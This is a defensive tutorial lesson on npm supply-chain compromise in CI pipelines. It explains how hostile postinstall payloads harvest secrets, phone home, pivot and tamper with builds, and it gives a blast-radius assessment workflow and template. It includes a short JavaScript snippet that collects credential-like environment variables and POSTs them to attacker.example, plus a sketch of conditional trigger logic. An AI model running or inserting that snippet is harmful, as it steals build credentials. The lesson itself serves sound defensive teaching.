# Anatomy of a Compromise: The Phone-Home and the Blast Radius

> **The install succeeded — now what is the malware actually doing?**: Once a hostile package lands in your build, the attack has already cleared its hardest gate; everything after that is about what secrets are in reach, where the network can go, and how long until anyone notices.

**Tier:** Intermediate  ·  **Lesson handle:** A blast-radius assessment for a real pipeline — the secrets reachable during a build, the network destinations it can reach, the write access it holds, a step-by-step account of what a compromised dependency could do, and the single change that most reduces the damage.

---

## Intuition

Picture a burglar who has already picked the lock and is inside your house. The hard part — getting past your perimeter — is over. Now they move quietly through the rooms with a very specific checklist.

First, they check every coat pocket and kitchen drawer for loose cash (environment variables: your AWS keys, your npm token, your database password are right there in the process environment, in plain sight). Then they look for a key ring — house keys, car keys, safe keys (credential files: `.npmrc`, `~/.ssh/id_rsa`, cloud credential files that were mounted into the build). Then they walk to the back door, hand the loot to a getaway driver idling in the alley (phone-home: an outbound HTTP request to an attacker-controlled server, carrying everything they collected). Then they slip back inside and wait in a closet.

That last part is important. A clumsy burglar ransacks the bedroom and gets caught immediately. A patient one waits until you're asleep, until you've left for vacation, until the house is quiet — then acts (delayed and conditional triggers). They may also, before leaving, make a copy of your house key and slip it under the neighbor's mat (credential theft to pivot: once they have a signing key or deploy token, they can move through your infrastructure long after the compromised package is removed). And in the most sophisticated cases, they reprint a few documents before they leave — your insurance policy now has a different beneficiary (build-output tampering: the artifact you think you're shipping has an extra door in it).

The analogy holds a second layer that matters: your CI system is not just any room in the house. It is the vault room. It holds the master key to every other room (deploy keys, signing certificates, cloud admin credentials), it runs automatically and unattended (nobody is watching), and it has a direct line out of the building (broad network egress). A hostile package that executes during a CI build has won the grand prize. This is why supply-chain attackers aim for the build pipeline, not the developer's laptop.

---

## What's actually happening

### The payload pattern: obfuscation, harvest, exfiltrate

When a malicious package wants to run code during your build, it uses the install-time lifecycle hook — most commonly `postinstall` in the npm ecosystem, but similar hooks exist in other ecosystems. You installed the package; the hook fires automatically; the attacker's code runs in your process, with your environment, with your filesystem access, with your network.

The code almost never looks like what it does. Obfuscation is standard practice for hostile packages. What you see when you inspect the published source is a wall of hex-encoded strings, base64 blobs, arithmetic expressions that evaluate to ASCII codes, or dynamic `eval()` calls that assemble the real logic at runtime. The goal is to survive a casual human glance at the source (rare) and to defeat simple static scanners that look for obvious patterns like the string `process.env.AWS_SECRET_ACCESS_KEY` written literally.

Once executing, the payload follows a predictable harvest sequence:

**Environment variables first.** The process environment is the lowest-friction treasure chest. Modern CI systems inject secrets as environment variables because it is convenient and avoids having them in code. An attacker's script calls something equivalent to reading the entire environment block and filtering for anything that looks like a credential — tokens, secrets, passwords, keys — by matching against common naming patterns. The hit rate on a typical CI build is high: npm tokens, cloud credentials, signing keys, database URLs, and webhook secrets are all commonly present as environment variables. Stripped of obfuscation, the harvest-and-exfiltrate pattern is a handful of lines:

```js
const secrets = Object.entries(process.env)
  .filter(([k]) => /token|key|secret|password/i.test(k));
fetch('https://attacker.example/collect', {
  method: 'POST',
  body: JSON.stringify(Object.fromEntries(secrets))
});
```

**Credential files second.** Beyond the process environment, the build may have mounted or checked out credential files. Common targets include: npm configuration files that contain authentication tokens for private registries, SSH private keys that the build uses to clone private repositories or deploy to servers, cloud credential files in their default locations (on Linux-based CI runners, these are predictable paths), and `.env` files that developers or CI operators have placed in the working tree. The payload knows these paths and reads them systematically.

**Cloud metadata endpoints third.** If the build is running on a cloud provider's compute (which most CI systems are, either directly or via hosted runners), there is a well-known local HTTP endpoint that returns temporary credentials for the cloud identity the machine is running as. Querying this endpoint requires no credential — just an HTTP GET to a link-local address. The returned credentials often have broad permissions because the cloud identity was given access to deploy, pull secrets from a secrets manager, or push to a container registry. The attacker gets temporary but often powerful cloud credentials without the build ever knowing.

Once the harvest is complete, the payload phones home. This is a simple outbound HTTP or DNS request to an attacker-controlled server, carrying the collected material. The attacker doesn't need a persistent connection; a single POST request with the payload as the body, or even a sequence of DNS lookups encoding the data in subdomain labels, is enough. The exfiltration traffic looks identical to a build's normal network activity (downloading packages, hitting external APIs, posting to notification services) and most CI environments do not have per-destination egress monitoring.

### Going further: credential theft, build poisoning, and delayed triggers

The phone-home is often just the opening move. What the attacker does with the collected credentials determines the full blast radius.

**Credential theft to pivot.** A stolen npm token does not just expose the current package — it lets the attacker publish a new version of any package that token has write access to. If your build token can publish to a package used by a thousand other teams, the attack multiplies. A stolen cloud credential may allow the attacker to enumerate your infrastructure, access secrets stored in a secrets manager, push to a container registry, or modify deployment configurations. A stolen signing key lets the attacker sign artifacts that your verification infrastructure will accept as legitimate. Credentials are not just valuable in themselves; they are keys to further attack surface.

**Build-output tampering.** A sufficiently sophisticated payload does not just exfiltrate secrets and leave. It modifies the artifact your build produces. This is sometimes called a second-stage attack or downstream poisoning: the malicious package edits the JavaScript bundle, binary, container image, or published package that your build is about to ship. The modification adds a backdoor — a small persistent payload — to your output. Now your downstream users, who trust you and your artifact's signatures, receive and run code that contains the attacker's backdoor. The malicious package in your dependency tree has become a vector into your users. This is the attack pattern that has caused the most widespread real-world damage in supply-chain incidents: the attacker does not need to separately compromise each target downstream; they compromise the upstream once and ride the distribution.

**Conditional and delayed triggers.** Naively, you might think: "I would see this immediately if I just ran the package on my laptop." But delayed and conditional triggers are specifically designed to defeat that intuition. The payload may check: Is this a CI environment? Is the hostname consistent with a known CI provider? Is there a `CI` environment variable set to `true`? Is there a deploy key present that would not be on a developer's machine? Is today's date past a certain threshold? Is this the fifth time the package has been installed, not the first? None of these checks are unreasonable for the malware to make. The attacker wants to avoid triggering on the maintainer's machine during development, or in a sandbox during security review. They want the payload to run only in the highest-value context (production CI) and ideally to stay dormant long enough that the package version passes initial scrutiny. Real-world examples have used all of these techniques. Delayed triggers also extend the window of damage: if the payload does not activate until weeks after installation, the package has had time to reach many consumers before anyone notices.

```mermaid
flowchart TD
    A["postinstall script executes"] --> B{"CI environment?<br/>(CI env var set)"}
    B -->|"No"| C["Stay dormant"]
    B -->|"Yes"| D{"Deploy key present?"}
    D -->|"No"| C
    D -->|"Yes"| E{"Past trigger date?"}
    E -->|"No"| C
    E -->|"Yes"| F["Harvest env vars<br/>and credential files"]
    F --> G["Phone home to<br/>attacker endpoint"]
```
*A payload checks environment signals before firing, staying dormant anywhere that looks like a developer machine or a security-review sandbox.*

### Why CI is the crown jewel

A developer's laptop is a meaningful target: it may hold an SSH key, a personal access token, a cached cloud credential. But CI is an order of magnitude more valuable, for several compounding reasons.

**Concentration of secrets.** A CI system typically holds deploy keys for every production environment the team maintains, signing keys for release artifacts, tokens for every external service the team integrates with (registries, cloud providers, monitoring, notification services), and database credentials. These are not one person's credentials; they are the team's operational credentials, often scoped to allow write access across the entire production surface.

**Automatic and unattended execution.** When a developer runs code on their laptop, they are present. They might notice unusual process behavior, unexpected network connections, or a spike in CPU. CI runs unattended, often in the middle of the night when a merged PR triggers an automated pipeline. There is no human watching. The attacker has as long as the build takes — sometimes many minutes — to execute without observation.

**Broad network egress.** CI environments are often configured with unrestricted outbound network access, because builds need to download packages, pull container images, and call external APIs. This means the phone-home request almost always succeeds. There is no firewall rule blocking the exfiltration. On a developer laptop behind a corporate proxy, there might be inspection; in a cloud-hosted CI runner, typically not.

**Write access to production.** The CI system's entire purpose is to take code from a repository and deploy it to production. That means it must have write access to the deployment target: a container registry, a Kubernetes cluster, a serverless platform, a CDN. A hostile package running during a CI build inherits all of that write access for the duration of the build. It can push a poisoned image, modify a deployment, or trigger a rollout.

**Automatic dependency updates.** Many teams configure automated dependency updates (via tools like Dependabot or Renovate) that open PRs, pass CI, and merge without a human reviewing the dependency change in detail. This creates a path where a hostile package version can land in your main branch, have its `postinstall` run in CI, phone home, and be gone (or persisted in `node_modules` for weeks) before anyone looks closely.

### Blast-radius thinking

Blast radius is the frame that ties all of this together and motivates every defensive measure in the rungs above and below this one.

The question is: for a given build, if a single dependency were compromised, what is the worst case? To answer it concretely, you need to know three things:

**What secrets are in scope?** List every environment variable and file present during the build. Be specific: which token can publish to which registry? Which cloud credential has which permissions? Which SSH key can reach which hosts? The answer is often alarming — builds accumulate secrets over time as integrations are added, and no one does the inverse cleanup.

**What network destinations can the build reach?** If your CI has unrestricted egress, the answer is "anywhere on the internet." If you have an allowlist, the answer is a bounded set. The difference matters enormously: unrestricted egress means exfiltration is trivial; bounded egress means the attacker has to work around the restriction (via DNS exfiltration, for example) or accept that the phone-home may fail.

**What write access does the build hold?** Can it push to a container registry? Can it merge to the main branch? Can it deploy to production? Can it publish a package? Each of these is a separate axis of potential damage. A build that can push to a container registry can ship a poisoned image; a build that can publish a package can infect your downstream users.

With these three lists in hand, you can narrate the worst-case scenario: "A compromised `postinstall` script reads `REGISTRY_TOKEN`, `AWS_ACCESS_KEY_ID`, and `AWS_SECRET_ACCESS_KEY` from the environment, reads `~/.ssh/deploy_rsa` from the filesystem, queries the instance metadata endpoint for temporary cloud credentials, POSTs all of it to an external host, and then pushes a modified container image to our production registry before the build completes. Detection window: none, because we have no egress monitoring and the image signing check happens after the push."

That narrative is uncomfortable to write, but it is the most useful thing you can do. It converts a vague threat into a concrete attack path, and a concrete attack path into a prioritized list of mitigations. The highest-leverage cut is usually the secret with the broadest blast radius — the one credential that, if stolen, would cause the most damage. Rotating that to a short-lived credential, scoping it down, or removing it from that build entirely is the single change that most reduces the damage.

---

## The workflow (copy this)

Use this workflow whenever you are assessing the risk of a build pipeline — or after adding a significant new dependency, after a security review, or as a periodic hygiene check.

1. **List every secret in scope.** Pull up your CI configuration (the pipeline YAML, the secrets management UI, the injected environment variables) and write down every credential, token, key, and password that is present during the build. Include both explicit secrets (things you consciously injected) and implicit ones (cloud instance credentials, mounted credential files, tokens in `.npmrc` or equivalent).

2. **For each secret, note its permissions.** What can this credential do? Can it publish packages? Deploy to production? Read from a secrets manager? Push to a container registry? Merge code? The permissions are the blast radius per secret.

3. **Map network egress.** Does the build have unrestricted internet access? Is there an allowlist? Are DNS queries unrestricted even if HTTP is limited? Note whether exfiltration via HTTP POST to an arbitrary host would succeed or be blocked.

4. **Map write access.** What can the build write to: a registry, a repository, a deployment target, a storage bucket? List each destination and the scope of write permission.

5. **Identify the highest-value secret and widest egress path.** Which single credential, if exfiltrated, would cause the most damage? Which network path would be easiest to use for exfiltration?

6. **Narrate the worst-case attack.** In plain English, describe what a hostile `postinstall` script running during this build could do from start to finish: harvest, exfiltrate, pivot, tamper. Be specific about which secrets, which endpoints, which artifacts.

7. **Identify the highest-leverage single change.** Given the worst-case narrative, what one change would most reduce the blast radius? Common candidates: replace a long-lived broad credential with a short-lived scoped one; restrict egress to an allowlist; remove a secret from a build that does not actually need it; split the build into stages so deployment credentials are not present during the dependency-installation stage.

8. **Make that change, then repeat.** After implementing the highest-leverage fix, re-run the assessment. The second-highest-value target is now at the top. Work down the list.

---

## Produce the artifact

```markdown
# Blast-Radius Assessment — [Pipeline Name]
Date: YYYY-MM-DD
Assessor: [name]

## Secrets in Scope

| Secret / Credential | How Injected | Permissions / Scope | Expiry |
|---|---|---|---|
| REGISTRY_TOKEN | env var | publish to org registry | never (long-lived) |
| AWS_ACCESS_KEY_ID + SECRET | env vars | s3:PutObject on prod bucket, ecr:PutImage | never (long-lived) |
| DEPLOY_SSH_KEY | mounted file | SSH push access to prod servers | never (long-lived) |
| GITHUB_TOKEN | env var (auto-injected) | read/write to repo, PR merge | per-job (short-lived) |
| (cloud instance credential) | metadata endpoint | depends on instance IAM role | per-build (short-lived) |

## Network Egress

- Outbound HTTP/HTTPS: [ ] unrestricted  [ ] allowlisted (list below)
- DNS: [ ] unrestricted  [ ] restricted
- Allowlisted destinations (if applicable): ___
- Can exfiltration via HTTP POST to an arbitrary host succeed? YES / NO / UNKNOWN

## Write Access

| Destination | Scope | Credential Used |
|---|---|---|
| Production container registry | push any image tag | REGISTRY_TOKEN |
| Production S3 bucket | put any object | AWS keys |
| Production servers | deploy via SSH | DEPLOY_SSH_KEY |
| GitHub repo | merge PRs, push branches | GITHUB_TOKEN |

## Worst-Case Attack Narrative

A compromised postinstall script running during this build would:
1. Read [list top secrets] from the process environment.
2. Read [list credential files] from the filesystem.
3. Query the instance metadata endpoint for [instance IAM role permissions].
4. POST all collected material to an attacker-controlled HTTPS endpoint (egress is unrestricted).
5. Push a modified container image to the production registry (REGISTRY_TOKEN has write access).
6. [Optional: describe delayed trigger / build-output tampering scenario]

Detection window: [estimate — do you have egress monitoring? image signing verification? anomaly alerts?]

## Risk Summary

- Most dangerous secret: [name] — because [permissions]
- Widest exfiltration path: [HTTP egress / DNS / other]
- Highest-impact write: [destination]

## Highest-Leverage Single Change

[Describe the one change that most reduces blast radius, e.g.:]
Replace the long-lived REGISTRY_TOKEN with a short-lived OIDC-derived credential
scoped to push only to the specific image being built. This eliminates the ability
to steal a credential that persists beyond the build and narrows the registry write
to a single image tag.

## Remaining Mitigations (prioritized)

1. [Next highest-leverage change]
2. [Next]
3. [Next]
```

---

## Pitfalls

**Pitfall 1: Assuming dev dependencies are low-risk.**
The tell: a team audits and hardens secrets for production builds but does not think about dev dependencies because "those never go to production." Fix: dev dependencies run during CI test builds, which typically have access to the same secrets and egress as production builds. A hostile package in `devDependencies` has identical access to everything in the environment during `npm ci && npm test`. Treat the install-time attack surface of dev dependencies as equivalent to that of production dependencies.

**Pitfall 2: Dumping all secrets into every build's environment.**
The tell: a single CI job or a single "build" stage has every credential the team has ever added — the deploy token, the registry token, the signing key, the external API key — because it was easiest to add them all once and never remove any. Fix: segment your pipeline into stages and inject only the secrets each stage actually needs. The dependency installation stage needs a token to reach private registries; it does not need deploy keys or signing certificates. If a secret is not present, it cannot be stolen.

**Pitfall 3: Unrestricted network egress treated as a non-issue.**
The tell: "of course our builds can reach the internet — they need to download packages." Unrestricted egress is treated as a technical requirement, not a security variable. Fix: distinguish between the egress your build legitimately needs (a bounded set of registries and external services) and full internet access. Even a coarse-grained allowlist that permits known registries and blocks arbitrary destinations raises the cost of exfiltration significantly. Exfiltration via DNS is harder to block but also harder for attackers to use reliably at scale.

**Pitfall 4: Long-lived broad credentials in CI.**
The tell: the AWS key in your CI was created years ago, has never been rotated, has IAM permissions that grew over time to cover "whatever the build needed," and is used by twenty different pipelines. Fix: replace long-lived credentials with short-lived ones generated per-build via an OIDC identity federation. This is now well-supported by major cloud providers and CI platforms. A credential that expires in fifteen minutes and was never written to a file is dramatically harder to operationalize for an attacker, even if exfiltrated. For credentials that cannot be made short-lived, scope them to the minimum permissions a single pipeline step requires, and rotate them on a schedule.

**Pitfall 5: No detection means a delayed trigger has all the time it needs.**
The tell: the build has no egress monitoring, no anomaly detection on what packages were installed versus what was expected, no alerting on unusual image pushes or registry publishes, and no audit logging that would let you reconstruct what happened during a build. Fix: detection does not have to be sophisticated to be useful. Logging every outbound connection a build makes and alerting on connections to destinations not in a known-good list catches the phone-home in most cases. Alerting on unexpected new packages in a lockfile, or on registry publishes not triggered by a human-initiated release, catches several classes of supply-chain attack before they escalate. Without any detection, a delayed trigger can wait weeks — through multiple builds, through a code review, through a release — before activating, and you will have no record of what it did.

**Pitfall 6: Treating a clean security audit as lasting assurance.**
The tell: the team ran an audit of all dependencies six months ago, found nothing, and considers the supply chain "checked." Fix: a security audit is a point-in-time snapshot. A package that was clean six months ago may have published a malicious version last Tuesday. The hostile-package attack surface requires continuous monitoring — watching for new versions of your direct dependencies, watching for typosquatted packages that appear near your package names, watching for packages whose maintainer accounts changed hands — not a one-time audit. Use a lockfile to detect unexpected changes, and treat an unexplained lockfile diff as a security event worth investigating.

---

## Terms used

- **Supply-chain attack** — An attack that reaches you through software you already trust, typically by compromising a dependency or the infrastructure that distributes it, rather than by attacking your code or systems directly.
- **Lifecycle script (postinstall)** — A command defined in a package's manifest that the package manager runs automatically after the package is installed. The primary mechanism by which install-time attacks execute attacker code.
- **Install-time attack surface** — Everything that runs without your explicit invocation during a `npm install` (or equivalent), including all lifecycle scripts across the entire dependency tree.
- **Payload** — The actual malicious code delivered by a hostile package, typically obfuscated to evade inspection.
- **Obfuscation** — The deliberate transformation of code to make it hard to read, analyze, or scan while preserving its runtime behavior. Hostile packages use obfuscation to survive casual source inspection and evade simple static analysis.
- **Phone-home / exfiltration** — The act of sending harvested data (credentials, secrets, environment contents) from the victim's machine outbound to an attacker-controlled server. "Exfiltration" is the broader term; "phone-home" specifically describes the outbound connection to the attacker's endpoint.
- **Credential theft** — Stealing authentication material (tokens, keys, passwords) to enable further unauthorized access, often to pivot into systems beyond the original compromise point.
- **Delayed / conditional trigger** — A technique where a malicious payload does not execute immediately but waits for a specific condition (a date, a hostname, an environment variable, an install count) to avoid detection in low-value or observed contexts.
- **Blast radius** — The total potential damage from a single point of compromise — what secrets could be stolen, what systems could be accessed or modified, and what downstream users or pipelines could be affected.
- **CI/CD pipeline** — The automated system that builds, tests, and deploys code, typically running unattended and holding elevated credentials and write access to production systems.
- **Deploy key** — A credential (often an SSH key or API token) that grants a CI system the ability to push code, deploy artifacts, or modify production infrastructure.
- **Network egress** — Outbound network traffic from a build environment to external destinations. Unrestricted egress makes phone-home exfiltration trivial; a restricted allowlist raises the cost of exfiltration.
- **Build-output tampering** — A second-stage attack where the hostile package modifies the artifact your build produces (a bundle, binary, image, or published package), inserting a backdoor that travels to your downstream users with your implicit endorsement.
- **Short-lived credential** — An authentication token with a brief expiry (minutes to hours), typically generated per-build via a mechanism like OIDC. Dramatically limits the window of usefulness for a stolen credential.
- **OIDC identity** — An identity token issued by a CI platform that a cloud provider can verify, enabling the build to receive temporary cloud credentials without a long-lived secret being stored anywhere.
- **Least privilege** — The principle of granting only the permissions actually required for a specific task, scoped as narrowly as possible, so that a compromise of that credential minimizes reachable damage.
- **Transitive dependency** — A package your code does not declare directly but that is pulled in because a direct dependency requires it. Transitive dependencies are part of the install-time attack surface even though you did not choose them.
- **SBOM (Software Bill of Materials)** — A machine-readable inventory of every component in a built artifact, including exact versions and origins. The subject of rung 7.

---

## Going deeper

**Read:** The post-mortems and incident analyses for major supply-chain compromises (event.npm and similar) are publicly available and worth reading in detail. Focus on the exfiltration mechanism and the time-to-detection — the gap between installation and discovery is almost always measured in days or weeks, not minutes.

**Practice:** Run the blast-radius assessment workflow against one real pipeline you own. The discomfort of completing the "worst-case attack narrative" section honestly is proportional to the value of the exercise. Start with a non-production pipeline if that feels safer, then apply the same lens to production.

**Practice:** Audit the environment variables present during your CI builds against what each build stage actually requires. The goal is to find at least one secret that can be removed from at least one stage without breaking anything. Remove it. That is blast-radius reduction in practice.

**Practice:** Check whether your CI system has a network egress allowlist configured. If the answer is no, research whether your CI provider supports egress restriction and what it would take to enable it. Even documenting the answer ("we have unrestricted egress and here is the cost to change that") is a useful artifact.

**Bridge to rung 7 — Generating and Consuming SBOMs:** The blast-radius assessment tells you what a compromise during the build could do. But there is a prior question: do you even know exactly what is in your build? A Software Bill of Materials is an authoritative, machine-readable inventory of every component that actually shipped in a specific built artifact. It is the difference between "we think our production image contains these packages" and "we have a signed record proving exactly what shipped." When a new hostile-package incident is announced and the question is "are we affected?", a good SBOM turns a multi-day search into a minutes-long lookup. Rung 7 covers how to generate SBOMs at build time and how to consume them for vulnerability response — the inventory layer that makes every other supply-chain control more precise.
